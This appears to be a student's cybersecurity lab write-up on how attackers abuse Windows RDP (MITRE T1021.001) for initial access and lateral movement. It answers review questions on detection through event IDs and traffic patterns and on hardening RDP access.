* YouTube Link: [Video of RDP Client Connection](https://youtu.be/W0qPXad3ZV4?si=Q7mbAyy-0GI9nWN-)

| |
| :---- |
| 2. an explanation of how RDP is used by threat actors for initial access and lateral movement:

#### RDP is a built-in Windows protocol (default TCP 3389) that gives full graphical, interactive control of a remote desktop. Because it’s a legitimate administrative tool, attackers love it and it allows them to operate as a real user with no exploit required. In terms of Initial access: Once an attacker obtains valid credentials through phishing, password spraying, credential dumps, etc.; they can log straight into any internet-exposed or VPN-reachable RDP host. In terms of Lateral movement, attackers harvest more credentials and then can hop toward domain controllers, file servers, or admin workstations. Each hop uses the same “legitimate login” cover, so it blends into normal admin traffic.

| |
| :---- |
| 3. the MITRE ATT&CK technique ID.  
#### The main technique is T1021.001 — Remote Services: Remote Desktop Protocol

***

**Questions to Answer:** 
1. How does an RDP session differ from a Meterpreter session in terms of attacker capabilities?
#### Meterpreter is powerful and automated but “loud” to defenders; RDP is less feature-rich as a hacking toolkit but far quieter because it is a legitimate tool. Attackers often use Meterpreter to establish and expand a foothold, then pivot to RDP (or other valid-account methods) for hands-on-keyboard work that evades detection.
2. Why is RDP a preferred method for attackers who want to interact with a graphical environment?
#### Since RDP is built into Windows, it requires no extra tooling that antivirus or EDR might flag, and clicking through a desktop is simpler than chaining command-line steps. This makes it a classic “living off the land” technique because it abuses a trusted feature instead of deploying detectable malware.
3. What network monitoring indicators would suggest unauthorized RDP access?
#### Key signs include RDP traffic (port 3389) from unusual sources such as external IPs or workstation-to-workstation connections.  Rare or service/admin accounts logging in interactively are also suspicious. These are most reliable when correlated with Windows logs; notably Event ID 4624 Logon Type 10, 4625 for failures, and Terminal Services events.
4. How can organizations restrict RDP access to reduce the attack surface?
#### The most important step is never exposing RDP to the internet.  It should be placed behind a VPN, Remote Desktop Gateway, or jump host and requiring Multi-factor Authentication (MFA) so stolen credentials alone aren’t enough. In addition to enforcing Network Level Authentication, firewalling port 3389 to specific admin subnets, and limiting the Remote Desktop Users group to least privilege further reduce exposure. And finally, strong passwords, account lockout, patching, and disabling RDP on hosts that don’t need it are all good defenses.

***

|⚠️ REMEMBER! ⚠️|
| :---- |
| **Don't forget to turn the firewall back on:**
<img width="1057" height="359" alt="image" src="https://github.com/user-attachments/assets/4c3bbc9d-882b-4744-b85e-c22e00b11c66" />

